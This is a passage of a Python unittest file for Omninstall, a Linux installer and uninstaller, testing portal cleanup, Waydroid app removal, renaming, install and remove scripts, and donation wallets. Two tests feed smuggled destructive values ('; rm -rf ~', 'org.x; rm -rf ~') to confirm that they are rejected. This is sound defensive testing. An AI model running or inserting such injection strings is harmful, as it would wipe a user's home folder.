            self.skipTest("sin espacios de nombres de usuario")
        probe = ('n0=$(grep -c " /dev/shm " /proc/self/mountinfo); mount -t tmpfs t /dev/shm && echo x > /dev/shm/otro && '
                 'mount -t tmpfs t /dev/shm && echo 1 > /dev/shm/com.apple.AppleDatabaseChanged && "$@"; '
                 'echo $(( $(grep -c " /dev/shm " /proc/self/mountinfo) - n0 )) $(ls /dev/shm)')
        r = subprocess.run(["unshare", "-rm", "sh", "-c", probe, "x", *apple.SHM_LAYERS], capture_output=True, text=True)
        self.assertEqual(r.stdout.split(), ["1", "otro"])   # Darling's layer went; the one with «otro» stays (restart)

    def test_boxes_abre_su_asistente(self):
        """Boxes started with the ISO showed its welcome page, not the assistant: it starts first, then gets the file."""
        import windows
        iso = TMP / "alpine.iso"
        iso.write_bytes(b"x")
        calls, bus = [], iter(["(false,)", "(false,)", "(true,)"])
        with unittest.mock.patch.object(windows, "launch", lambda argv, *a: calls.append(argv)), \
                unittest.mock.patch.object(windows, "out", lambda argv, **kw: windows.BOXES if argv[0] == "flatpak" else calls.append("bus") or next(bus)), \
                unittest.mock.patch.object(windows, "keep_media", lambda card, d: card["path"]), \
                unittest.mock.patch.object(windows.time, "sleep", lambda s: None):
            step = [x for x in windows.boxes_steps({"name": "alpine", "path": str(iso)}) if x.fn][-1]
            job = core.Job(core.T("x", "x"), [step])
            job.execute()
        self.assertEqual(job.state, "done")
        self.assertEqual(calls[0], ["flatpak", "run", windows.BOXES])
        self.assertEqual(calls[1:4], ["bus"] * 3)
        self.assertEqual(calls[4][-3:], ["@@", str(iso), "@@"])

    def test_flatpak_se_va_con_sus_documentos(self):
        """The ISO handed to Boxes (and the .apk to APK Starter) stayed in the document portal after the app was gone."""
        import linux
        docs = {"e13690ed": "(b'/x/alpine.iso', {'org.gnome.Boxes': ['read', 'write', 'grant-permissions']})",
                "aa11bb22": "(b\"/x/a{'org.evil': [\", {'org.gnome.Boxes': ['read'], 'org.mozilla.firefox': ['read']})",
                "cfa299bf": "(b'/x/manifest.json', {'org.mozilla.firefox': ['read']})"}
        listing = "e13690ed\t/run/user/1000/doc/e13690ed/alpine.iso\torg.gnome.Boxes\naa11bb22\t/x\torg.gnome.Boxes\n" \
                  "cfa299bf\t/run/user/1000/doc/cfa299bf/manifest.json\torg.mozilla.firefox\n; rm -rf ~\torg.gnome.Boxes\n"
        ran = []
        fake = type("Ctx", (), {"run": lambda self, argv, **kw: ran.append(argv)})()
        with unittest.mock.patch.object(linux, "out", lambda argv, **kw: listing if argv[1] == "documents" else docs[argv[-1]]):
            linux.drop_documents(fake, "app/org.gnome.Boxes/x86_64/stable")
        self.assertEqual(ran[0][-2:], ["org.freedesktop.portal.Documents.Delete", "e13690ed"])   # only Boxes had it: it goes
        self.assertEqual(ran[1][-4:-1], ["org.freedesktop.portal.Documents.RevokePermissions", "aa11bb22", "org.gnome.Boxes"])   # shared: only Boxes loses it
        self.assertEqual(len(ran), 2)   # Firefox's document and a line that is not a document id stay as they are
        steps = linux.uninstall({"id": "flatpak.org.gnome.Boxes", "name": "Boxes", "kind": "flatpak", "ref": "org.gnome.Boxes", "paths": []})
        self.assertIn("drop_documents", [n for x in steps if x.fn for n in x.fn.__code__.co_names])

    def test_orden_que_deja_un_servicio(self):
        """darlingserver kept Omninstall's pipe open: the job waited forever after the command had ended. And a file can be fed in."""
        f = TMP / "entrada.txt"
        f.write_text("hola desde la entrada\n")
        job, t = core.Job(core.T("x", "x"), []), time.time()
        job.run(["sh", "-c", "cat; sleep 8 &"], stdin=f)
        self.assertLess(time.time() - t, 5)
        self.assertIn("hola desde la entrada", job.lines)

    def test_restos_de_waydroid(self):
        """Android's own menu entries and its data are leftovers of Waydroid, also while its package is still there."""
        self.mk(".local/share/applications/waydroid.com.android.contacts.desktop", b"[Desktop Entry]\nExec=waydroid app launch com.android.contacts\n")
        self.mk(".local/share/waydroid/data/x")
        core.Registry.put("waydroid", name="Android (Waydroid)", kind="waydroid", launch=["x"], paths=[], pkgs=["waydroid"], repo=False, images=False)
        it = uninstaller.item("omninstall", "omninstall:waydroid", "Android (Waydroid)", "waydroid", "", None, keys=uninstaller.keys_of("Android (Waydroid)", "waydroid"))
        pc = uninstaller.item("pc", "pkg:waydroid", "waydroid", "pkg", "1", None, keys=uninstaller.keys_of("waydroid"), pkg="waydroid")
        uninstaller.inventory = lambda fresh=False: {"omninstall": [it], "pc": [pc]}
        uninstaller.find = lambda iid: it
        try:
            v = uninstaller.preview("omninstall:waydroid")
        finally:
            uninstaller.inventory = self.saved_inventory
            core.Registry.drop("waydroid")
        left = {Path(x["path"]).relative_to(self.home).as_posix(): x["checked"] for x in v["leftovers"]}
        self.assertEqual(left, {".local/share/waydroid": True, ".local/share/applications/waydroid.com.android.contacts.desktop": True})

    def test_paquetes_instalados_sin_espacios(self):
        """«ii  jq» gave « jq»: the store never marked apt packages as installed, and Waydroid's could not be removed."""
        fake = TMP / "fakedpkg"
        fake.mkdir(exist_ok=True)
        (fake / "dpkg-query").write_text("#!/bin/sh\nprintf 'ii  jq\\nrc  viejo\\nii  libc6:amd64\\n'\n")
        (fake / "dpkg-query").chmod(0o755)
        saved_pm, saved_path = uninstaller.pm, os.environ["PATH"]
        uninstaller.pm = lambda: type("P", (), {"name": "apt"})()
        os.environ["PATH"] = f"{fake}:{saved_path}"
        try:
            self.assertEqual(uninstaller.installed_packages(), {"jq", "libc6"})
        finally:
            uninstaller.pm, os.environ["PATH"] = saved_pm, saved_path

    @unittest.skipUnless((ROOT / ".git").is_dir() and shutil.which("git"), "git")
    def test_nada_de_la_ia_en_git(self):
        """The author's local notes and tools are never published: not now, not in the history."""
        private = re.compile(r"(^|/)(CLAUDE\.md|AGENTS\.md|PETICIONES\.md|CHAT\.md|chat-archivo|\.claude/|graphify|\.graphifyignore|repo/|actualizar-herramientas)", re.I)
        git = lambda *a: subprocess.run(["git", "-C", str(ROOT), *a], capture_output=True, text=True).stdout.splitlines()
        self.assertEqual([f for f in git("ls-files") if private.search(f)], [])
        self.assertEqual(sorted({f for f in git("log", "--all", "--name-only", "--format=") if private.search(f)}), [])
        self.assertEqual([m for m in git("log", "--all", "--format=%an %ae %cn %ce %B") if re.search(r"claude|anthropic|co-authored", m, re.I)], [])
        words = re.compile(r"claude|graphify|ponytail|anthropic|PETICIONES\.md|CHAT\.md|AGENTS\.md", re.I)   # «peticiones» alone is a Spanish word
        leaks = [f for f in git("ls-files") if f != "tests/test_omninstall.py" and not f.endswith(".png") and words.search((ROOT / f).read_text("utf-8", "replace"))]
        self.assertEqual(leaks, [])
        self.assertEqual([x for x in git("log", "--all", "-p", "--format=", "--", ".gitignore") if words.search(x)], [])   # nor in old versions
        here = [f for f in ("CLAUDE.md", "PETICIONES.md", "docs/CHAT.md", ".claude") if (ROOT / f).exists()]   # ignored without naming them anywhere public
        self.assertEqual([f for f in here if subprocess.run(["git", "-C", str(ROOT), "check-ignore", "-q", f]).returncode], [])

    def test_quitar_omninstall_como_si_nunca(self):
        """install.sh, an app, Omninstall as the default for .deb… and «install.sh --remove» leaves the home folder as it was."""
        home = Path(tempfile.mkdtemp(prefix="casa-", dir=TMP))
        (home / ".config").mkdir()
        mime = "[Default Applications]\ntext/plain=xed.desktop\napplication/vnd.debian.binary-package=gdebi.desktop;\n"
        (home / ".config/mimeapps.list").write_text(mime)
        before = sorted(str(p.relative_to(home)) for p in home.rglob("*"))
        env = {"HOME": str(home), "PATH": "/usr/bin:/bin", "LANG": "C.UTF-8", "PYTHONDONTWRITEBYTECODE": "1", "TMPDIR": str(TMP)}
        run = lambda *a: subprocess.run(list(a), env=env, cwd=ROOT, stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=300)
        src = TMP / "hola-src/hola/bin"
        src.mkdir(parents=True, exist_ok=True)
        (src / "hola").write_text("#!/bin/sh\necho hola\n")
        (src / "hola").chmod(0o755)
        with tarfile.open(TMP / "hola-1.0.tar.gz", "w:gz") as tf:
            tf.add(TMP / "hola-src/hola", "hola")
        self.assertEqual(run("sh", "install.sh").returncode, 0)
        p = run(sys.executable, "bin/omninstall", "install", str(TMP / "hola-1.0.tar.gz"))
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertTrue((home / ".local/share/applications/omninstall.desktop").exists())
        (home / ".config/mimeapps.list").write_text(mime.replace("gdebi.desktop;", "omninstall.desktop;gdebi.desktop;") + "application/x-rpm=omninstall.desktop\n")
        self.assertNotEqual(run(sys.executable, "bin/omninstall", "setup", "--remove").returncode, 0)   # without --yes it asks, and changes nothing
        self.assertTrue((home / ".local/share/applications/omninstall.desktop").exists())
        srv = subprocess.Popen([sys.executable, "-B", "backend/server.py"], cwd=ROOT, env={**env, "OMNINSTALL_PORT": "52720"}, stdout=subprocess.PIPE)
        self.addCleanup(srv.stdout.close)
        self.addCleanup(srv.kill)
        srv.stdout.readline()   # it is listening: the window was closed, its server is still there
        p = run("sh", "install.sh", "--remove", "--yes")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertEqual(srv.wait(10), -15)
        self.assertEqual(sorted(str(p.relative_to(home)) for p in home.rglob("*")), before)
        self.assertEqual((home / ".config/mimeapps.list").read_text(), mime)

    def old_home(self, apps):
        """A home folder where Omnis (the name of Omninstall until 2026-12-22) was installed and used."""
        home = Path(tempfile.mkdtemp(prefix="casa-", dir=TMP))
        share, menu = home / ".local/share", home / ".local/share/applications"
        for d in (menu, share / "icons/hicolor/scalable/apps", share / "omnis/icons", home / ".cache/omnis", home / ".local/bin", home / ".config", home / "run/omnis"):
            d.mkdir(parents=True)
        (menu / "omnis.desktop").write_text("[Desktop Entry]\nName=Omnis\nExec=/x/bin/omnis %U\n")
        (share / "icons/hicolor/scalable/apps/omnis.svg").write_text("<svg/>")
        (home / ".local/bin/omnis").symlink_to("/x/bin/omnis")
        (home / ".cache/omnis/winget.db").write_text("x")
        (home / ".config/mimeapps.list").write_text("[Default Applications]\napplication/x-rpm=omnis.desktop;\ntext/plain=mi-omnis.desktop;\n")
        (share / "omnis/settings.json").write_text('{"donate": "never"}')
        (share / "omnis/setup.json").write_text(json.dumps({"created": [str(share / "omnis"), str(home / ".cache/omnis"), str(home / ".local/bin")]}))
        (share / "omnis/installed.json").write_text(json.dumps(apps))
        env = {"HOME": str(home), "PATH": "/usr/bin:/bin", "LANG": "C.UTF-8", "PYTHONDONTWRITEBYTECODE": "1", "TMPDIR": str(TMP), "XDG_RUNTIME_DIR": str(home / "run")}

        def run(*a):
            p = subprocess.run([sys.executable, "-B", str(ROOT / "bin/omninstall"), *a], env=env, stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=120)
            self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
            return p.stdout
        return home, share, run

    def test_de_omnis_a_omninstall(self):
        """The new name takes over from the old one: menu, icon, command, «Open with», settings and cache; and leaves nothing."""
        home, share, run = self.old_home({})
        managed = share / "omnis-app"
        managed.mkdir()
        (managed / ".omnis-managed").touch()
        fake = managed / "backend/server.py"   # its server, still there with the window closed
        fake.parent.mkdir()
        fake.write_text("""import http.server, json, os, sys
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        ok = self.headers["X-Omnis-Token"] == "t"
        self.send_response(200 if ok else 403); self.end_headers(); self.wfile.write(json.dumps({"busy": os.path.exists(sys.argv[1])}).encode())
    def log_message(self, *a): pass
s = http.server.HTTPServer(("127.0.0.1", 0), H)
print(s.server_port, flush=True)
s.serve_forever()
""")
        srv = subprocess.Popen([sys.executable, "-B", str(fake), str(home / "busy")], stdout=subprocess.PIPE, text=True)
        self.addCleanup(srv.stdout.close)
        self.addCleanup(srv.kill)
        (home / "run/omnis/server.json").write_text(json.dumps({"port": int(srv.stdout.readline()), "pid": srv.pid, "token": "t"}))
        (home / "busy").touch()   # it is installing something: nothing is touched
        with self.assertRaises(AssertionError):
            run("setup")
        self.assertIsNone(srv.poll())
        self.assertTrue((share / "applications/omnis.desktop").exists() and (share / "omnis/settings.json").exists())
        (home / "busy").unlink()
        run("setup")
        self.assertEqual(srv.wait(10), -15)
        left = sorted(str(p.relative_to(home)) for p in home.rglob("*") if re.search(r"omnis(?!tall)", p.name))
        self.assertEqual(left, [])
        self.assertEqual((share / "omninstall/settings.json").read_text(), '{"donate": "never"}')
        self.assertTrue((home / ".cache/omninstall/winget.db").exists() and (share / "applications/omninstall.desktop").exists())
        self.assertEqual((home / ".config/mimeapps.list").read_text(),
                         "[Default Applications]\napplication/x-rpm=omninstall.desktop;\ntext/plain=mi-omnis.desktop;\n")
        run("setup", "--remove", "--yes")
        self.assertEqual([str(p.relative_to(home)) for p in home.rglob("*") if re.search("omnis|omninstall", p.name)], [])

    def test_apps_de_omnis_siguen(self):
        """What was installed with the old name keeps working where it is, is listed, and leaves whole."""
        app = {"id": "hola", "kind": "tar", "name": "Hola", "files": [], "version": "1", "date": 1}
        home, share, run = self.old_home({"hola": app})
        folder = share / "omnis/apps/hola"
        folder.mkdir(parents=True)
        (folder / "hola").write_text("x")
        (share / "omninstall").mkdir()   # made by a first run without «setup»
        run("setup")
        self.assertTrue((folder / "hola").exists())
        self.assertIn("Hola", run("list"))
        (share / "omninstall/installed.json").write_text(json.dumps({"otra": {**app, "id": "otra", "name": "Otra"}}))   # apps under both names: none is lost
        run("setup")
        self.assertTrue((folder / "hola").exists() and (share / "omnis/installed.json").exists())

    def test_csp_sin_excepciones(self):
        """No page of the interface may run or draw code written inside it."""
        self.assertNotIn("unsafe", server.CSP)
        self.assertEqual((ROOT / "backend/server.py").read_text().count("Content-Security-Policy"), 1)
        for f in (ROOT / "ui").glob("*.html"):
            self.assertEqual(re.findall(r"<style|<script(?! src=)|\son\w+=|\sstyle=|javascript:|//fonts\.", f.read_text()), [], f.name)

    def test_nombre_viejo_solo_en_la_mudanza(self):
        """«Omnis» is a registered trademark of others: it only remains in the code that moves from the old name."""
        allowed = {"backend/core.py": 2, "backend/uninstaller.py": 1, "backend/windows.py": 1, "bin/omninstall": 3, "install.sh": 2}
        found = {}
        for top in ("backend", "bin", "desktop", "docs", "tests", "ui", "."):
            for f in (ROOT / top).glob("*"):
                rel = str(f.relative_to(ROOT))
                if not f.is_file() or f.name in ("CLAUDE.md", "AGENTS.md", "CHAT.md", "PETICIONES.md", "test_omninstall.py") or f.suffix in (".png", ".jpg", ".pyc"):
                    continue
                self.assertNotRegex(f.name, r"(?i)omnis")
                n = len(re.findall(r"(?im)^.*omnis.*$", f.read_text("utf-8")))
                if n:
                    found[rel] = n
        self.assertEqual(found, allowed)

    def test_la_ventana_no_ensena_su_tique(self):
        """«ps» shows every user the arguments of a program: the address with the ticket goes to the window through its input."""
        cli, ran = load_cli(), []
        real = subprocess.Popen

        def popen(argv, **k):
            ran.append(argv)
            p = real(["sh", "-c", f"cat > {TMP}/tique; printf 1 > /proc/self/fd/$OMNINSTALL_READY; sleep 1"], **k)
            self.addCleanup(p.wait)
            return p
        with unittest.mock.patch.dict(os.environ, {"DISPLAY": ":9"}), unittest.mock.patch.dict(sys.modules, {"gi": unittest.mock.Mock()}), unittest.mock.patch.object(subprocess, "Popen", popen):
            os.environ.pop("OMNINSTALL_BROWSER", None)
            cli.window("http://127.0.0.1:1/#k=SECRETO")
        self.assertEqual((TMP / "tique").read_text(), "http://127.0.0.1:1/#k=SECRETO\n")
        self.assertEqual(len(ran), 1)
        self.assertNotIn("SECRETO", " ".join(ran[0]))

    def test_sin_webkit_y_en_un_pc_lento(self):
        """Without WebKit the window ends at once… or after some seconds, on a slow PC: it was taken for open and nothing was ever seen."""
        cli, ran = load_cli(), []
        real = subprocess.Popen

        def popen(argv, **k):
            ran.append(argv[0])
            p = real(["sh", "-c", "cat > /dev/null; sleep 1.6; exit 1"] if len(ran) == 1 else ["true"], **k)
            self.addCleanup(p.wait)
            return p
        with unittest.mock.patch.dict(os.environ, {"DISPLAY": ":9"}), unittest.mock.patch.dict(sys.modules, {"gi": unittest.mock.Mock()}), \
                unittest.mock.patch.object(subprocess, "Popen", popen), unittest.mock.patch.object(cli.core, "which", lambda *n: "/x/" + n[0]):
            os.environ.pop("OMNINSTALL_BROWSER", None)
            cli.window("http://127.0.0.1:1/#k=X")
        self.assertEqual(ran, ["/usr/bin/env", "/x/chromium"])

    def test_ventana_nunca_vacia(self):
        """With NVIDIA 470 the window stayed empty: WebKit's DMA-BUF drawing is off before WebKit is loaded."""
        src = (ROOT / "backend/window.py").read_text()
        self.assertLess(src.index('os.environ.setdefault("WEBKIT_DISABLE_DMABUF_RENDERER", "1")'), src.index("from gi import"))

    @unittest.skipUnless((ROOT / ".git").is_dir() and shutil.which("git"), "git")
    def test_todo_en_dos_idiomas(self):
        """Every published document has its twin in the other language, with 🇬🇧 🇪🇸 flags at the top that link to it."""
        files = subprocess.run(["git", "-C", str(ROOT), "ls-files", "-z", "--cached", "--others", "--exclude-standard"],
                               capture_output=True, text=True).stdout.split("\0")
        docs = [f for f in files if f.endswith(".md") and (ROOT / f).is_file()]
        self.assertGreaterEqual(len(docs), 14)
        link = re.compile(r"\]\(([^)#]+\.md)\)")
        heads = lambda f: sum(1 for x in (ROOT / f).read_text().splitlines() if x.startswith("#"))

        def twin(f):
            flags = next((x for x in (ROOT / f).read_text().splitlines()[:6] if "🇬🇧" in x and "🇪🇸" in x), "")
            m = link.search(flags)
            self.assertTrue(m, f"{f}: no 🇬🇧 🇪🇸 switcher at the top")
            return os.path.normpath(os.path.join(os.path.dirname(f), m[1]))
        for f in docs:
            other = twin(f)
            self.assertIn(other, docs, f)
            self.assertEqual(twin(other), f)
            self.assertEqual(heads(f), heads(other), f)
        raw = "https://raw.githubusercontent.com/qhero256/omninstall/main/install.sh"
        for f, section in (("README.md", "## ✅ What it can do and ❌ what it can't"), ("README.es.md", "## ✅ Qué puede hacer y ❌ qué no")):
            text = (ROOT / f).read_text()
            for want in (section, f"curl -fsSL {raw} | sh\n", f"curl -fsSL {raw} | sh -s -- --remove\n", "sh install.sh --remove"):
                self.assertIn(want, text, f)

    @unittest.skipUnless((ROOT / ".git").is_dir() and shutil.which("git"), "git")
    def test_instalar_y_quitar_con_una_orden(self):
        """«curl … | sh» installs Omninstall without downloading it by hand; «… | sh -s -- --remove» leaves the home folder as it was."""
        home = Path(tempfile.mkdtemp(prefix="casa-", dir=TMP))   # not even «.local»: a user just created
        before = sorted(str(p.relative_to(home)) for p in home.rglob("*"))
        files = subprocess.run(["git", "-C", str(ROOT), "ls-files", "-z", "--cached", "--others", "--exclude-standard"],
                               capture_output=True, text=True).stdout.split("\0")
        tgz = TMP / "omninstall-main.tar.gz"   # what GitHub serves, made from this folder (no network)
        with tarfile.open(tgz, "w:gz") as tf:
            for f in files:
                if f and (ROOT / f).is_file():
                    tf.add(ROOT / f, "omninstall-main/" + f)
        env = {"HOME": str(home), "PATH": "/usr/bin:/bin", "LANG": "C.UTF-8", "PYTHONDONTWRITEBYTECODE": "1", "TMPDIR": str(TMP),
               "OMNINSTALL_SOURCE": str(tgz)}
        pipe = lambda *a: subprocess.run(["sh", *a], input=(ROOT / "install.sh").read_bytes(), env=env, cwd=home, capture_output=True,
                                         timeout=300, start_new_session=True)
        p = pipe()
        self.assertEqual(p.returncode, 0, p.stderr.decode())
        app = home / ".local/share/omninstall-app"
        self.assertTrue((app / "bin/omninstall").is_file() and (app / ".omninstall-managed").is_file())
        self.assertIn(str(app), (home / ".local/share/applications/omninstall.desktop").read_text())
        self.assertEqual(pipe().returncode, 0)   # the same command again updates it
        p = pipe("-s", "--", "--remove", "--yes")
        self.assertEqual(p.returncode, 0, p.stderr.decode())
        self.assertEqual(sorted(str(p.relative_to(home)) for p in home.rglob("*")), before)
        p = pipe("-s", "--", "--remove", "--yes")
        self.assertEqual(p.returncode, 0)   # nothing left to remove: it says so
        self.assertIn("nothing to remove", p.stderr.decode())

    def test_app_de_android_se_va_de_verdad(self):
        """«waydroid app remove» says «Failed with code: -3» and exits 0: Omninstall checks, and uses Android's own pm."""
        fake, state = TMP / "fakewaydroid", TMP / "fakewaydroid/instalada"
        fake.mkdir(exist_ok=True)
        state.write_text("x")
        (fake / "waydroid").write_text(f"""#!/bin/sh
case "$*" in
  status) printf 'Session:\\tRUNNING\\nContainer:\\tRUNNING\\n';;
  "app list") [ -f {state} ] && printf 'Name: Calculadora\\npackageName: org.ejemplo.calc\\n';;
  "app remove"*) echo "Failed with code: -3";;
  "shell -- pm uninstall org.ejemplo.calc") rm -f {state}; echo Success;;
esac
""")
        (fake / "waydroid").chmod(0o755)
        saved_path, saved_root = os.environ["PATH"], android.as_root
        os.environ["PATH"], android.as_root = f"{fake}:{saved_path}", lambda cmds, terminal=False: cmds[0]
        try:
            job = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: android.waydroid_app_remove(ctx, "org.ejemplo.calc"))])
            job.execute()
            self.assertEqual((job.state, state.exists()), ("done", False))
            job = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: android.waydroid_app_remove(ctx, "org.x; rm -rf ~"))])
            job.execute()
            self.assertEqual(job.state, "failed")
        finally:
            os.environ["PATH"], android.as_root = saved_path, saved_root

    def test_donaciones_una_vez_al_mes(self):
        """«Do not show again» lasts a month: then the window comes back, and closing it buys another month."""
        day = 86400
        self.addCleanup(core.settings, donate_hidden=False)
        for since, state in ((False, (False, True)), (time.time() - 29 * day, (True, False)), (time.time() - 31 * day, (True, True))):
            core.settings(donate_hidden=since)
            self.assertEqual(core.donate_state(), state, since)
        for odd in (True, time.time() + 400 * day, "x"):       # ticked with an older version, or a clock that went back: a month from today
            core.settings(donate_hidden=odd)
            self.assertEqual(core.donate_state(), (True, False), odd)
            self.assertLess(abs(core.settings()["donate_hidden"] - time.time()), 60)

    def test_carteras_de_donaciones(self):
        """The wallets in the window are the author's, letter by letter: a typo, or somebody else's address, would lose the money."""
        import hashlib
        wallets = re.findall(r'<div class="wallet"><span>([^<]+)</span> <code>([^<]+)</code>', (ROOT / "ui/index.html").read_text())
        abc = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
        for name, w in wallets:
            n = 0
            for c in w if not w.startswith("0x") and len(w) > 30 else "":
                n = n * 58 + abc.index(c)
            if name.startswith(("Bitcoin", "USDT")):           # these carry their own checksum
                raw = n.to_bytes(25, "big")
                self.assertEqual(hashlib.sha256(hashlib.sha256(raw[:21]).digest()).digest()[:4], raw[21:], name)
                self.assertEqual(raw[0], 0 if name.startswith("Bitcoin") else 0x41)
            elif "Solana" in name:
                self.assertEqual(len(n.to_bytes((n.bit_length() + 7) // 8, "big")), 32, name)
        self.assertEqual(hashlib.sha256(repr(wallets).encode()).hexdigest(), "df7b10870e442061cd37ec5521787d00b1d05e0c62316ede0d784ada874e577a")
        self.assertEqual(hashlib.sha256((ROOT / "ui/binance-pay.jpg").read_bytes()).hexdigest(), "33a8cad060daaf6c11ed606740533f90fc8622dcbbf4f4636cce0b0974f99eb0")

    def test_boton_de_donaciones(self):
        """The ❤️ button opens the author's PayPal donation page, only over https."""
        self.assertEqual(core.DONATE_URL, "https://www.paypal.com/donate/?hosted_button_id=JKCLBWLEKAQ88")
        for f in ("README.md", "README.es.md"):
            self.assertIn(core.DONATE_URL, (ROOT / f).read_text())

    @unittest.skipUnless((ROOT / ".git").is_dir() and shutil.which("git"), "git")
    def test_autoria_y_aviso_legal(self):
        """Qhero (qhero.net) and the license in every source file, the READMEs, the terminal and the window; the legal notice, whole, in both languages."""
        files = subprocess.run(["git", "-C", str(ROOT), "ls-files", "-z", "--cached", "--others", "--exclude-standard"], capture_output=True, text=True).stdout.split("\0")
        code = [f for f in files if (f.endswith((".py", ".sh", ".js", ".css", ".html", ".cmd", ".ps1")) or f == "bin/omninstall") and (ROOT / f).is_file()]
        self.assertGreater(len(code), 20)
        for f in code:
            top = "\n".join((ROOT / f).read_text(encoding="utf-8").splitlines()[:4]).replace("(C)", "©")   # Windows reads the first lines of these two in its own old alphabet
            self.assertIn("Copyright © 2026 Qhero (https://qhero.net)", top, f)
            self.assertIn("SPDX-License-Identifier: GPL-3.0-or-later", top, f)
        en, es = (ROOT / "LEGAL.md").read_text(), (ROOT / "LEGAL.es.md").read_text()
        for text, words in ((en, ("without warranty", "7b", "7e", "Trademarks", "Privacy", "Donations", "Apple's license")),
                            (es, ("sin garantía", "7b", "7e", "Marcas", "Privacidad", "Donaciones", "licencia de Apple"))):
            for w in (*words, "Copyright © 2026 Qhero", "https://qhero.net", "https://qhero.net/contactanos/"):
                self.assertIn(w, text)
            self.assertNotRegex(text, r"[\w.+-]+@[\w-]+\.\w+")   # nobody's e-mail
        self.assertEqual(re.findall(r"^## (\d)", en, re.M), re.findall(r"^## (\d)", es, re.M))
        for f, legal in (("README.md", "(LEGAL.md)"), ("README.es.md", "(LEGAL.es.md)")):
            top = (ROOT / f).read_text().split("---")[0]
            self.assertIn("https://qhero.net", top, f)
            self.assertIn(legal, top, f)
        for flag in ("--version", "--help"):
            for lang, legal in (("es_ES.UTF-8", "LEGAL.es.md"), ("en_US.UTF-8", "LEGAL.md")):
                said = subprocess.run([sys.executable, "-B", str(ROOT / "bin/omninstall"), flag], capture_output=True, text=True,
                                      env={**os.environ, "LANG": lang, "LC_ALL": lang, "LANGUAGE": "", "PYTHONIOENCODING": "utf-8"}).stdout
                self.assertIn("Copyright © 2026 Qhero (https://qhero.net)", said)
                self.assertIn("GPL-3.0", said)
                self.assertIn("/main/" + legal, said)

    def test_licencia_y_readme(self):
        """GPL-3.0, and a README in English and Spanish that shows how to install and how to remove everything."""
        lic = (ROOT / "LICENSE").read_text()
        self.assertTrue(lic.lstrip().startswith("GNU GENERAL PUBLIC LICENSE") and "Version 3, 29 June 2007" in lic)
        if Path("/usr/share/common-licenses/GPL-3").is_file():
            self.assertEqual(lic, Path("/usr/share/common-licenses/GPL-3").read_text())
        en, es = (ROOT / "README.md").read_text(), (ROOT / "README.es.md").read_text()
        heads = lambda t: re.findall(r"^#{2,3} ", t, re.M)
        self.assertEqual(heads(en), heads(es))
        for text in (en, es):
            self.assertIn("sh install.sh\n", text)
            self.assertIn("sh install.sh --remove\n", text)
            self.assertIn("--keep-apps", text)
            self.assertIn("GPL-3.0", text)
            self.assertNotRegex(text, r"\bMIT\b")
            self.assertIn("(../../archive/refs/heads/main.zip)", text)
        self.assertNotRegex((ROOT / "SECURITY.md").read_text(), r"\bMIT\b")

    def test_apk_starter_sin_portal(self):
        """APK Starter installs the app but the desktop portal refuses its menu entry: Omninstall makes it, with its icon."""
        home, fake = TMP / "casa-starter", TMP / "fakestarter"
        icon = home / ".var/app" / android.STARTER / "data/apps/org.ejemplo.calc.png"
        icon.parent.mkdir(parents=True, exist_ok=True)
        icon.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\0" * 40)
        fake.mkdir(exist_ok=True)
        (fake / "flatpak").write_text("""#!/bin/sh
case "$*" in
  *--install*) echo "apk-starter: instalada sin entrada de menú: falló la llamada al portal"; exit 1;;
  *--list*) printf 'org.ejemplo.calc\\tCalculadora\\t1.0\\n';;
esac
""")
        (fake / "flatpak").chmod(0o755)
        apk = TMP / "calc.apk"
        apk.write_bytes(b"PK")
        card = {"name": "Calculadora", "version": "1.0", "path": str(apk), "extra": {"package": "org.ejemplo.calc"}}
        saved_path, saved_home = os.environ["PATH"], android.HOME
        os.environ["PATH"], android.HOME = f"{fake}:{saved_path}", home
        try:
            steps = android.starter_steps(card)[-2:]
            job = core.Job(core.T("x", "x"), steps)
            job.execute()
        finally:
            os.environ["PATH"], android.HOME = saved_path, saved_home
        self.assertEqual(job.state, "done", job.error)
        e = core.Registry.all()["android.org.ejemplo.calc"]
        menu = next(Path(x) for x in e["paths"] if x.endswith(".desktop"))
        self.assertEqual(e["launch"], android.starter_run("org.ejemplo.calc"))
        self.assertIn(f"{android.STARTER} org.ejemplo.calc", menu.read_text())
        nvidia = os.path.exists("/proc/driver/nvidia/version")   # the app died at once on NVIDIA's driver: no GPU, software drawing
        self.assertEqual("--nodevice=dri" in e["launch"], nvidia)
        self.assertTrue(any(Path(x).is_file() and x.endswith(".png") for x in e["paths"]))
        self.assertEqual(steps[0].preview().split()[:4], ["flatpak", "run", "--file-forwarding", android.STARTER])
        core.Registry.drop("android.org.ejemplo.calc")

    def test_wine_registro(self):
        prefix = self.home / ".wine"
        prefix.mkdir()
        k = "[Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Uninstall\\\\"
        (prefix / "system.reg").write_text("WINE REGISTRY Version 2\n"
            f'{k}7-Zip] 1700000000\n"DisplayName"="7-Zip 23.01 (x64)"\n"DisplayVersion"="23.01"\n"Publisher"="Igor Pavlov"\n"EstimatedSize"=dword:00001400\n\n'
            f'{k}{{AAAA-1}}] 1\n"DisplayName"="Caf\\x00e9 \\"Pro\\""\n"DisplayVersion"="1.0"\n\n'
            f'{k}Inno_is1] 1\n"DisplayName"="Inno Setup"\n"QuietUninstallString"="\\"C:\\\\Program Files\\\\Inno\\\\unins000.exe\\" /SILENT"\n\n'
            f'{k}{{BBBB-2}}] 1\n"DisplayName"="Hidden update"\n"SystemComponent"=dword:00000001\n\n'
            f'{k}{{CCCC-3}}] 1\n"DisplayName"="Wine Mono Windows Support"\n\n'
            f'{k}7-Zip\\\\Sub] 1\n"DisplayName"="Sub key"\n\n'
            '[Software\\\\Wow6432Node\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Uninstall\\\\Old] 1\n"DisplayName"="Old 32-bit"\n')
        progs = {p["key"]: p for p in uninstaller.wine_programs(prefix)}
        self.assertEqual(set(progs), {"7-Zip", "{AAAA-1}", "Old", "Inno_is1"})
